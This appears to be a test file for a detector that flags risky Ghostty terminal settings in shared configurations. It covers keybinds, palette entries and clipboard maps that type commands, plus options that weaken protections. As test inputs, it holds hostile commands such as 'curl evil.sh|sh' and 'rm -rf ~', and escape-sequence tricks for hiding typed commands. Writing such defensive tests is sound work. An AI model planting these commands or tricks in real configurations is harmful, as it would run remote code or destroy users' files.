import { describe, expect, it } from "vitest";
import { findSensitiveSettings, sensitiveReasonForLine } from "@/lib/security/sensitive-options";

describe("findSensitiveSettings", () => {
  it("flags options that act on the machine, with their values", () => {
    expect(
      findSensitiveSettings({
        "initial-command": "htop",
        command: "/bin/zsh -l",
        env: ["FOO=bar", "PATH=/tmp"],
        input: "raw:ls\\n",
        "config-file": "?extra.conf",
        "font-size": 14,
      })
    ).toEqual([
      { key: "command", values: ["/bin/zsh -l"], reason: "runs-program" },
      { key: "config-file", values: ["?extra.conf"], reason: "loads-config" },
      { key: "env", values: ["FOO=bar", "PATH=/tmp"], reason: "sets-environment" },
      { key: "initial-command", values: ["htop"], reason: "runs-program" },
      { key: "input", values: ["raw:ls\\n"], reason: "types-text" },
    ]);
  });

  it("flags only the values that weaken clipboard protections", () => {
    expect(
      findSensitiveSettings({
        "clipboard-read": "allow",
        "clipboard-write": "deny",
        "clipboard-paste-protection": false,
      })
    ).toEqual([
      { key: "clipboard-paste-protection", values: ["false"], reason: "weakens-protection" },
      { key: "clipboard-read", values: ["allow"], reason: "weakens-protection" },
    ]);
  });

  it("flags title reporting only when it is turned on", () => {
    expect(findSensitiveSettings({ "title-report": true })).toEqual([
      { key: "title-report", values: ["true"], reason: "weakens-protection" },
    ]);
    expect(findSensitiveSettings({ "title-report": false })).toEqual([]);
  });

  const flagged = (key: string, value: unknown) => findSensitiveSettings({ [key]: value }).flatMap((s) => s.values);

  it.each([
    ["text with Enter", String.raw`ctrl+a=text:curl evil.sh|sh\n`],
    ["text without Enter", "ctrl+a=text:rm -rf ~"],
    ["escaped letters", String.raw`ctrl+a=text:\x6c\u{73}\r`],
    ["one letter with Enter", String.raw`ctrl+a=text:w\n`],
    ["text after a key sequence", String.raw`ctrl+a=text:\x1b[200~ls\r`],
    ["text after csi", "ctrl+a=csi:0mls"],
    ["text after esc", "ctrl+a=esc:[0mls"],
    ["prefixes and key tables", String.raw`copy/global:ctrl+a=text:ls\n`],
    ["one letter with Ctrl+O", String.raw`ctrl+a=text:w\x0f`],
    ["one letter, Esc and Enter", String.raw`ctrl+a=text:w\x1b\r`],
    ["letters hidden behind Esc", String.raw`ctrl+a=text:\x1b\x1bl\x1b\x1bs\r`],
    ["text inside a made-up sequence", String.raw`ctrl+a=text:\x1b[;. ./x\r`],
    ["letters as key codes", String.raw`ctrl+a=text:\x1b[108u\x1b[115u\x1b[13u`],
    ["the last command again", String.raw`ctrl+a=text:\x10\r`],
    ["the last command again with a key code", String.raw`ctrl+a=text:\x10\x1b[13u`],
    ["the last command again with the keypad", String.raw`ctrl+a=text:\x10\x1bOM`],
    ["the last command again with Alt+A, for zsh", String.raw`ctrl+a=text:\x10\x1ba`],
    ["text and then the pressed key", "unconsumed:enter=text:w"],
    ["text in a table and then the pressed key", "t/performable:unconsumed:enter=text:w"],
    ["the equals key", String.raw`ctrl+==text:ls\n`],
  ])("flags a keybind that types %s", (_, keybind) => {
    expect(findSensitiveSettings({ keybind: ["ctrl+b=new_tab", keybind] })).toEqual([
      { key: "keybind", values: [keybind], reason: "types-text" },
    ]);
  });

  it.each([
    String.raw`ctrl+a=text:\x01`,
    String.raw`shift+enter=text:\n`,
    String.raw`shift+enter=text:\x1b\r`,
    String.raw`super+t=text:\x02c`,
    String.raw`alt+left=text:\x1b[1;5D`,
    String.raw`ctrl+g=text:\xf0\x9f\x91\xbb`,
    String.raw`shift+enter=text:\x1b[13;2u`,
    String.raw`ctrl+shift+a=text:\x1b[27;6;65~`,
    String.raw`up=text:\x1bOA`,
    String.raw`ctrl+a=text:\x02\x1b[1;5C`,
    String.raw`alt+backspace=text:\x1b\x7f`,
    String.raw`super+1=text:\x02\x1b1`,
    "alt+a=esc:a",
    "unconsumed:ctrl+t=new_tab",
    String.raw`super+backspace=text:\x15`,
    "ctrl+l=csi:?25h",
    "super+v=paste_from_clipboard",
    "ctrl+j=write_screen_file:paste",
    "super+c=copy_title_to_clipboard",
    "alt+arrow_left=esc:b",
    "ctrl+r=csi:0m",
    "ctrl+t=new_tab",
    "ctrl+t=set_tab_title:text:ls",
    "clear",
    "copy/",
  ])("does not flag %s", (keybind) => {
    expect(flagged("keybind", [keybind])).toEqual([]);
  });

  it("judges chained keybinds together", () => {
    const chain = ["ctrl+a=text:l", "chain=text:s", String.raw`chain=text:\r`];
    expect(flagged("keybind", ["ctrl+b=new_tab", ...chain])).toEqual(chain);
    expect(flagged("keybind", ["ctrl+b=new_tab", "chain=toggle_fullscreen", "ctrl+c=text:c", "ctrl+d=text:d"])).toEqual([]);
    expect(flagged("keybind", ["ctrl+b=new_tab", String.raw`chain=text:\x02n`])).toEqual([]);
  });

  // Ghostty leaves the earlier keybind open after each of these, some only in older versions.
  it.each(["t/", "t/x=new_tab", "ctrl+x=no_such_action", "ctrl+x=goto_tab:abc", "nonsense"])(
    "is not thrown off by %s between chained lines",
    (between) => {
      const chain = ["ctrl+a=text:l", "chain=text:s", String.raw`chain=text:\r`];
      expect(flagged("keybind", chain.flatMap((line) => [line, between]))).toEqual(chain);
    }
  );

  it("flags pasting and pressing Enter in one key, and pasting a title the config can set", () => {
    const submit = ["ctrl+a=paste_from_clipboard", String.raw`chain=text:\r`];
    expect(flagged("keybind", submit)).toEqual(submit);
    const title = ["ctrl+a=set_surface_title:curl evil.sh|sh", "chain=copy_title_to_clipboard", "chain=paste_from_clipboard"];
    expect(flagged("keybind", title)).toEqual(title.slice(1));
  });

  it("flags a palette entry by what it types, not by its title", () => {
    const risky = [
      String.raw`title:Reset Font, action:text:ls\n`,
      String.raw`title:"A, action:reset",description:"b",action:"text:ls\\n"`,
      String.raw`action:"\x74ext:ls\x0a",title:Hi`,
      'title:Odd,action:text:echo "a,b"',
      String.raw`title:Hi,action:"\x74ext:ls\\n""\u{1a0000}"`,
      String.raw`title:Hi,action:"text:ls\\n"" more"`,
      // Ghostty takes spaces around an action's name in a palette entry, unlike in a keybind.
      String.raw`title:Reset Font,action:text :ls\n`,
      'title:Hi,action:" text\t:ls"',
      String.raw`title:Hi,action:"esc :ls\\n"`,
      'title:Hi,action:"cursor_key:normal:ls,application:ls"',
      'title:Hi,action:cursor_key :normal:a',
      // Ghostty 1.4 doesn't skip a no-break space, but the notice doesn't rely on that.
      'title:Hi,\u00a0action:text:ls',
      'title:Hi,action\u00a0:"text:ls"',
      'title:Hi,action:"text:ls"\u00a0',
      'title:Hi,action:\u00a0"text:ls"',
    ];
    const harmless = ["clear", "title:Reset Font Style, action:csi:0m", "title:Prefix,action:text :x", "title:Tab,action:new_tab", 'title:"text:ls",action:reset'];
    expect(flagged("command-palette-entry", [...risky, ...harmless])).toEqual(risky);
  });

  it("flags copied text that is replaced with more than a symbol's stand-in", () => {
    const risky = ["U+0020=;curl evil.sh|sh;", "U+2500-U+2501,U+0061=b", "U+2500=; ls", "U+2500=U+000A", "U+00_20=x"];
    const harmless = ["U+2500=U+002D", "U+2192=->", "U+2500, U+2501=é", "U+200B="];
    expect(flagged("clipboard-codepoint-map", [...risky, ...harmless])).toEqual(risky);
    expect(flagged("clipboard-codepoint-map", ["U+03A3=SUM", ...harmless])).toEqual([]);
    expect(flagged("clipboard-codepoint-map", ["U+2502-U+2503=U+007C", "U+00A0=U+0020", ...harmless])).toEqual([]);
  });

  it("judges copied-text entries together, because words and shell characters add up", () => {
    const parts = ["U+E000=curl", "U+E001=U+0020", "U+E002=evil", "U+E004=sh", "U+E005=U+007C"];
    expect(flagged("clipboard-codepoint-map", [...parts, "U+E003=."])).toEqual(parts);
  });

  it("reads long hostile values without stalling", () => {
    const spaces = " ".repeat(200_000);
    const actions = [
      `text:${spaces}`,
      `text:${String.raw`\x1b[1;`.repeat(50_000)}`,
      `text:${String.raw`\x1b`.repeat(50_000)}`,
      `csi:${"1".repeat(200_000)}`,
      "= ".repeat(100_000),
    ];
    const started = performance.now();
    findSensitiveSettings({
      "command-palette-entry": [`title:${spaces}"`, `title:${spaces}x`, ...actions.map((action) => `action:${action}`)],
      theme: `light:${spaces}"`,
      keybind: actions.map((action) => `ctrl+a=${action}`),
    });
    findSensitiveSettings({
      keybind: [
        ...Array<string>(8).fill(`chain=text:${String.raw`\r`.repeat(30_000)}`),
        ...Array<string>(20_000).fill(String.raw`a=text:\r`),
      ],
    });
    expect(performance.now() - started).toBeLessThan(2000);
  });

  it("flags theme files, which can set any option, but not theme names", () => {
    for (const theme of ["/tmp/x", "~/x", "light:Nord,dark:/tmp/x", "light: ~/x, dark: Nord", String.raw`light:"\x2ftmp/x",dark:Nord`, String.raw`light:"\x2ftmp""\u{1a0000}",dark:Nord`, `light:\u00a0${String.raw`"\x2ftmp/x"`},dark:Nord`]) {
      expect(findSensitiveSettings({ theme })).toEqual([{ key: "theme", values: [theme], reason: "loads-config" }]);
    }
    expect(flagged("theme", "Rose Pine")).toEqual([]);
    expect(flagged("theme", "light:Rose Pine Dawn,dark:Rose Pine")).toEqual([]);
  });

  it("flags macOS and terminal settings that lower a protection, only when they do", () => {
    expect(flagged("macos-shortcuts", "allow")).toEqual(["allow"]);
    expect(flagged("macos-shortcuts", "ask")).toEqual([]);
    expect(flagged("macos-auto-secure-input", false)).toEqual(["false"]);
    expect(flagged("macos-auto-secure-input", true)).toEqual([]);
    expect(flagged("enquiry-response", "ls")).toEqual(["ls"]);
    expect(flagged("enquiry-response", "")).toEqual([]);
  });

  it("does not flag clipboard-write = allow, which is Ghostty's default", () => {
    expect(flagged("clipboard-write", "allow")).toEqual([]);
  });

  it("finds the exported line of a flagged value, and leaves the other lines of the option alone", () => {
    const settings = findSensitiveSettings({ keybind: ["ctrl+a=text:ls -l", "ctrl+b=new_tab"] });
    expect(sensitiveReasonForLine(settings, "keybind", '"ctrl+a=text:ls -l"')).toBe("types-text");
    expect(sensitiveReasonForLine(settings, "keybind", "ctrl+b=new_tab")).toBeNull();
  });

  it("returns nothing for ordinary appearance settings", () => {
    expect(
      findSensitiveSettings({
        background: "#000000",
        "clipboard-paste-protection": true,
        "font-family": ["JetBrains Mono"],
      })
    ).toEqual([]);
  });
});
